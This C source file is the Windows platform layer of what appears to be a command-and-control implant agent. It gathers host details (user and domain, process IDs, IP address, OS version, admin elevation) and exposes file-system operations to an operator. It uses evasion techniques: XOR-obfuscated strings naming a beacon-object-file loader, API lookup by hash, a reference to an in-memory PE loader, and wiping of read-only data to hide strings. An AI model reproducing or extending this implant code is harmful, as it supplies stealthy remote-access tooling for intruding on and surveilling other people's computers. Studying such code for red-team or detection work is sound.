/*
 * os.c — Windows implementation of the c2_platform contract.
 *
 * The dependency resolver (dynload.c) and the in-memory PE loader (image.c)
 * are separate files, mirroring the Linux ELF pair.
 */

#define WIN32_LEAN_AND_MEAN

#include "platform.h"

#include "api.h"
#include "api_hash.h"
#include "ndll.h"
#include "obf.h"

// clang-format off
#include <winsock2.h>
#include <windows.h>
#include <iphlpapi.h>
#include <ws2tcpip.h>
// clang-format on

#include <bcrypt.h>
#include <time.h>

const char *c2_platform_goos(void) {
  return "windows";
}

const char *c2_platform_goarch(void) {
#if defined(_M_X64) || defined(__x86_64__)
  return "amd64";
#elif defined(_M_IX86) || defined(__i386__)
  return "386";
#elif defined(_M_ARM64) || defined(__aarch64__)
  return "arm64";
#else
  return "unknown";
#endif
}

const char *c2_platform_module_ext(void) {
  return "dll";
}

size_t c2_platform_bof_dependency(char *out, size_t cap) {
  /* "coffloader", XORed with C2_OBF_KEY. */
  static const uint8_t name[] = {0x39, 0x35, 0x3c, 0x3c, 0x36,
                                 0x35, 0x3b, 0x3e, 0x3f, 0x28};
  return c2_obf_decode(name, sizeof(name), out, cap);
}

int c2_platform_username(char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return -1;
  if (c2_win_api_ensure(C2_WIN_API_ADVAPI32) != 0)
    return -1;
  char user[128];
  DWORD n = (DWORD)sizeof(user);
  if (!c2_wa.get_user_name_a(user, &n)) {
    out[0] = '\0';
    return -1;
  }

  /* USERDOMAIN is the NetBIOS domain, matching the Go agent's user name and
   * Cobalt Strike's User column. It is an environment read, not a DNS or
   * directory query. */
  char domain[128];
  DWORD dn =
      GetEnvironmentVariableA("USERDOMAIN", domain, (DWORD)sizeof(domain));
  if (dn > 0 && dn < sizeof(domain) && domain[0] != '\0')
    snprintf(out, cap, "%s\\%s", domain, user);
  else
    snprintf(out, cap, "%s", user);
  return 0;
}

typedef struct {
  PVOID Reserved1;
  PVOID PebBaseAddress;
  PVOID Reserved2[2];
  ULONG_PTR UniqueProcessId;
  ULONG_PTR InheritedFromUniqueProcessId;
} c2_process_basic_information;

void c2_platform_process_facts(c2_process_facts *out) {
  if (out == NULL)
    return;
  memset(out, 0, sizeof(*out));
  out->has_pid = 1;
  out->pid = (int64_t)GetCurrentProcessId();

  const char *cmdline = GetCommandLineA();
  if (cmdline != NULL)
    snprintf(out->cmdline, sizeof(out->cmdline), "%s", cmdline);

  c2_process_basic_information pbi;
  uint32_t returned = 0;
  if (c2_win_query_process_basic(&pbi, (uint32_t)sizeof(pbi), &returned) == 0 &&
      pbi.InheritedFromUniqueProcessId != 0) {
    out->has_ppid = 1;
    out->ppid = (int64_t)pbi.InheritedFromUniqueProcessId;
  }
}

static int adapter_ipv4(IP_ADAPTER_ADDRESSES *addrs, char *out, size_t cap) {
  for (IP_ADAPTER_ADDRESSES *aa = addrs; aa != NULL; aa = aa->Next) {
    if (aa->IfType == IF_TYPE_SOFTWARE_LOOPBACK ||
        aa->OperStatus != IfOperStatusUp)
      continue;
    for (IP_ADAPTER_UNICAST_ADDRESS *ua = aa->FirstUnicastAddress; ua != NULL;
         ua = ua->Next) {
      if (ua->Address.lpSockaddr == NULL ||
          ua->Address.lpSockaddr->sa_family != AF_INET)
        continue;
      const struct sockaddr_in *sin =
          (const struct sockaddr_in *)ua->Address.lpSockaddr;
      const uint8_t *b = (const uint8_t *)&sin->sin_addr.s_addr;
      if (b[0] == 127)
        continue;
      int n = snprintf(out, cap, "%u.%u.%u.%u", b[0], b[1], b[2], b[3]);
      if (n > 0 && (size_t)n < cap)
        return 0;
    }
  }
  return -1;
}

int c2_platform_primary_ip(char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return -1;
  if (c2_win_api_ensure(C2_WIN_API_IPHLPAPI) != 0)
    return -1;
  ULONG size = 0;
  DWORD flags = GAA_FLAG_SKIP_ANYCAST | GAA_FLAG_SKIP_MULTICAST |
                GAA_FLAG_SKIP_DNS_SERVER;
  if (c2_wa.get_adapters_addresses(AF_INET, flags, NULL, NULL, &size) !=
          ERROR_BUFFER_OVERFLOW ||
      size == 0)
    return -1;

  IP_ADAPTER_ADDRESSES *addrs = (IP_ADAPTER_ADDRESSES *)malloc(size);
  if (addrs == NULL)
    return -1;
  int rc = -1;
  if (c2_wa.get_adapters_addresses(AF_INET, flags, NULL, addrs, &size) ==
      NO_ERROR)
    rc = adapter_ipv4(addrs, out, cap);
  free(addrs);
  return rc;
}

int c2_platform_kernel(char *out, size_t cap) {
  return c2_platform_os_version(out, cap);
}

typedef LONG(WINAPI *c2_rtl_get_version_fn)(OSVERSIONINFOW *);

int c2_platform_os_version(char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return -1;
  void *ntdll = c2_win_module_find_hash(C2_HASH_MOD_NTDLL);
  c2_rtl_get_version_fn getver =
      ntdll != NULL ? (c2_rtl_get_version_fn)c2_win_module_symbol_hash(
                          ntdll, C2_HASH_RTLGETVERSION, 0)
                    : NULL;
  if (getver != NULL) {
    OSVERSIONINFOW vi;
    memset(&vi, 0, sizeof(vi));
    vi.dwOSVersionInfoSize = sizeof(vi);
    if (getver(&vi) == 0) {
      snprintf(out, cap, "Windows %lu.%lu.%lu", vi.dwMajorVersion,
               vi.dwMinorVersion, vi.dwBuildNumber);
      return 0;
    }
  }
  snprintf(out, cap, "Windows");
  return 0;
}

int c2_platform_is_elevated(void) {
  int native = c2_win_token_elevated();
  if (native >= 0)
    return native;
  if (c2_win_api_ensure(C2_WIN_API_ADVAPI32) != 0)
    return 0;
  HANDLE token = NULL;
  if (!c2_wa.open_process_token(GetCurrentProcess(), TOKEN_QUERY, &token))
    return 0;
  TOKEN_ELEVATION elevation;
  DWORD returned = 0;
  BOOL ok = c2_wa.get_token_information(token, TokenElevation, &elevation,
                                        (DWORD)sizeof(elevation), &returned);
  CloseHandle(token);
  return ok && elevation.TokenIsElevated != 0;
}

void c2_platform_sleep_ms(uint32_t ms) {
  c2_win_sleep_ms(ms);
}

uint64_t c2_platform_monotonic_ms(void) {
  return GetTickCount64();
}

int c2_platform_random(uint8_t *buf, size_t len) {
  if (buf == NULL && len != 0)
    return -1;
  if (len == 0)
    return 0;
  if (len > 0xffffffffu)
    return -1;
  if (c2_win_api_ensure(C2_WIN_API_BCRYPT) != 0)
    return -1;
  NTSTATUS status = c2_wa.bcrypt_gen_random(NULL, buf, (ULONG)len,
                                            BCRYPT_USE_SYSTEM_PREFERRED_RNG);
  return status == 0 ? 0 : -1;
}

/* ------------------------------------------------------------------------- */
/* Filesystem                                                                */
/* ------------------------------------------------------------------------- */

static int64_t filetime_to_unix(FILETIME ft) {
  ULARGE_INTEGER u;
  u.LowPart = ft.dwLowDateTime;
  u.HighPart = ft.dwHighDateTime;
  const uint64_t epoch = 116444736000000000ULL;
  if (u.QuadPart <= epoch)
    return 0;
  return (int64_t)((u.QuadPart - epoch) / 10000000ULL);
}

static uint32_t attributes_to_mode(DWORD attr) {
  if (attr & FILE_ATTRIBUTE_DIRECTORY)
    return C2_S_IFDIR | 0755u;
  if (attr & FILE_ATTRIBUTE_REPARSE_POINT)
    return C2_S_IFLNK | 0777u;
  uint32_t perm = (attr & FILE_ATTRIBUTE_READONLY) ? 0444u : 0644u;
  return C2_S_IFREG | perm;
}

c2_status c2_fs_stat_path(const char *path, c2_fs_stat *out) {
  if (path == NULL || out == NULL)
    return C2_ERR_ARG;
  c2_win_file_stat ws;
  if (c2_win_stat_file(path, &ws) == 0) {
    memset(out, 0, sizeof(*out));
    out->mode = attributes_to_mode(ws.attributes);
    out->is_dir = (ws.attributes & FILE_ATTRIBUTE_DIRECTORY) != 0;
    out->is_symlink = (ws.attributes & FILE_ATTRIBUTE_REPARSE_POINT) != 0;
    out->is_regular = !out->is_dir;
    out->size = ws.size;
    ULARGE_INTEGER u;
    u.QuadPart = (uint64_t)ws.last_write_filetime;
    FILETIME ft;
    ft.dwLowDateTime = u.LowPart;
    ft.dwHighDateTime = u.HighPart;
    out->mtime = filetime_to_unix(ft);
    return C2_OK;
  }
  DWORD attr = GetFileAttributesA(path);
  if (attr == INVALID_FILE_ATTRIBUTES)
    return C2_ERR_IO;

  memset(out, 0, sizeof(*out));
  out->mode = attributes_to_mode(attr);
  out->is_dir = (attr & FILE_ATTRIBUTE_DIRECTORY) != 0;
  out->is_symlink = (attr & FILE_ATTRIBUTE_REPARSE_POINT) != 0;
  /* stat(2) follows a symlink; the handle below does too, so a link to a file
   * is a regular source for ReadFile/UploadFile. */
  out->is_regular = !out->is_dir;

  HANDLE h = CreateFileA(path, 0,
                         FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                         NULL, OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, NULL);
  if (h == INVALID_HANDLE_VALUE)
    return C2_OK;
  BY_HANDLE_FILE_INFORMATION bi;
  if (GetFileInformationByHandle(h, &bi)) {
    ULARGE_INTEGER size;
    size.LowPart = bi.nFileSizeLow;
    size.HighPart = bi.nFileSizeHigh;
    out->size = size.QuadPart;
    out->mtime = filetime_to_unix(bi.ftLastWriteTime);
  }
  CloseHandle(h);
  return C2_OK;
}

typedef struct {
  const char *path;
  size_t len;
  c2_dir_cb cb;
  void *ctx;
} win_dir_list_ctx;

static int win_dir_emit(void *vctx, const char *name) {
  win_dir_list_ctx *lc = (win_dir_list_ctx *)vctx;
  char full[C2_PATH_MAX];
  int m = snprintf(full, sizeof(full), "%s%s%s", lc->path,
                   (lc->len > 0 && (lc->path[lc->len - 1] == '\\' ||
                                    lc->path[lc->len - 1] == '/'))
                       ? ""
                       : "\\",
                   name);
  if (m < 0 || (size_t)m >= sizeof(full))
    return 0;
  c2_fs_stat sb;
  if (c2_fs_stat_path(full, &sb) != C2_OK)
    return 0;
  return lc->cb(lc->ctx, name, &sb);
}

c2_status c2_fs_list_dir(const char *path, c2_dir_cb cb, void *ctx) {
  if (path == NULL || cb == NULL)
    return C2_ERR_ARG;
  win_dir_list_ctx lc = {path, strlen(path), cb, ctx};
  if (c2_win_list_dir(path, win_dir_emit, &lc) == 1)
    return C2_OK;
  char pattern[C2_PATH_MAX];
  size_t len = strlen(path);
  int n = snprintf(
      pattern, sizeof(pattern), "%s%s*", path,
      (len > 0 && (path[len - 1] == '\\' || path[len - 1] == '/')) ? "" : "\\");
  if (n < 0 || (size_t)n >= sizeof(pattern))
    return C2_ERR_ARG;

  WIN32_FIND_DATAA fd;
  HANDLE find = FindFirstFileA(pattern, &fd);
  if (find == INVALID_HANDLE_VALUE)
    return C2_ERR_IO;
  do {
    if (strcmp(fd.cFileName, ".") == 0 || strcmp(fd.cFileName, "..") == 0)
      continue;
    char full[C2_PATH_MAX];
    int m = snprintf(
        full, sizeof(full), "%s%s%s", path,
        (len > 0 && (path[len - 1] == '\\' || path[len - 1] == '/')) ? ""
                                                                     : "\\",
        fd.cFileName);
    if (m < 0 || (size_t)m >= sizeof(full))
      continue;
    c2_fs_stat sb;
    if (c2_fs_stat_path(full, &sb) != C2_OK)
      continue;
    if (cb(ctx, fd.cFileName, &sb) != 0)
      break;
  } while (FindNextFileA(find, &fd));
  FindClose(find);
  return C2_OK;
}

c2_status c2_fs_cwd(char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return C2_ERR_ARG;
  DWORD n = GetCurrentDirectoryA((DWORD)cap, out);
  if (n == 0 || (size_t)n >= cap)
    return C2_ERR_IO;
  return C2_OK;
}

c2_status c2_fs_chdir(const char *path) {
  if (path == NULL || path[0] == '\0' || !SetCurrentDirectoryA(path))
    return C2_ERR_IO;
  return C2_OK;
}

c2_status c2_fs_mkdir_p(const char *path) {
  if (path == NULL || path[0] == '\0')
    return C2_ERR_ARG;
  char tmp[C2_PATH_MAX];
  size_t len = strlen(path);
  if (len >= sizeof(tmp))
    return C2_ERR_ARG;
  memcpy(tmp, path, len + 1);
  for (char *p = tmp; *p != '\0'; p++)
    if (*p == '/')
      *p = '\\';

  for (char *p = tmp + 1; *p != '\0'; p++) {
    if (*p != '\\')
      continue;
    if (p == tmp + 1 && tmp[0] == '\\')
      continue; /* UNC or rooted path */
    if (p == tmp + 2 && tmp[1] == ':')
      continue; /* drive root */
    *p = '\0';
    if (!CreateDirectoryA(tmp, NULL) && GetLastError() != ERROR_ALREADY_EXISTS)
      return C2_ERR_IO;
    *p = '\\';
  }
  size_t tail = strlen(tmp);
  if (tail > 1 && tmp[tail - 1] == '\\')
    tmp[tail - 1] = '\0';
  if (!CreateDirectoryA(tmp, NULL) && GetLastError() != ERROR_ALREADY_EXISTS)
    return C2_ERR_IO;
  return C2_OK;
}

c2_status c2_fs_format_time(int64_t mtime, char *out, size_t cap) {
  if (out == NULL || cap == 0)
    return C2_ERR_ARG;
  time_t t = (time_t)mtime;
  struct tm *tm = localtime(&t);
  if (tm == NULL || strftime(out, cap, "%Y-%m-%d %H:%M:%S", tm) == 0) {
    snprintf(out, cap, "N/A");
    return C2_ERR_IO;
  }
  return C2_OK;
}

void c2_platform_wipe_rodata(void *ptr, size_t len) {
  if (ptr == NULL || len == 0)
    return;
  SYSTEM_INFO si;
  GetSystemInfo(&si);
  uintptr_t page = si.dwPageSize != 0 ? si.dwPageSize : 4096;
  uintptr_t addr = (uintptr_t)ptr;
  uintptr_t start = addr & ~(page - 1);
  uintptr_t end = (addr + len + page - 1) & ~(page - 1);
  DWORD old = 0;
  if (!c2_win_protect((void *)start, (SIZE_T)(end - start), PAGE_READWRITE,
                      &old))
    return;
  memset(ptr, 0, len);
  (void)c2_win_protect((void *)start, (SIZE_T)(end - start), old, &old);
}
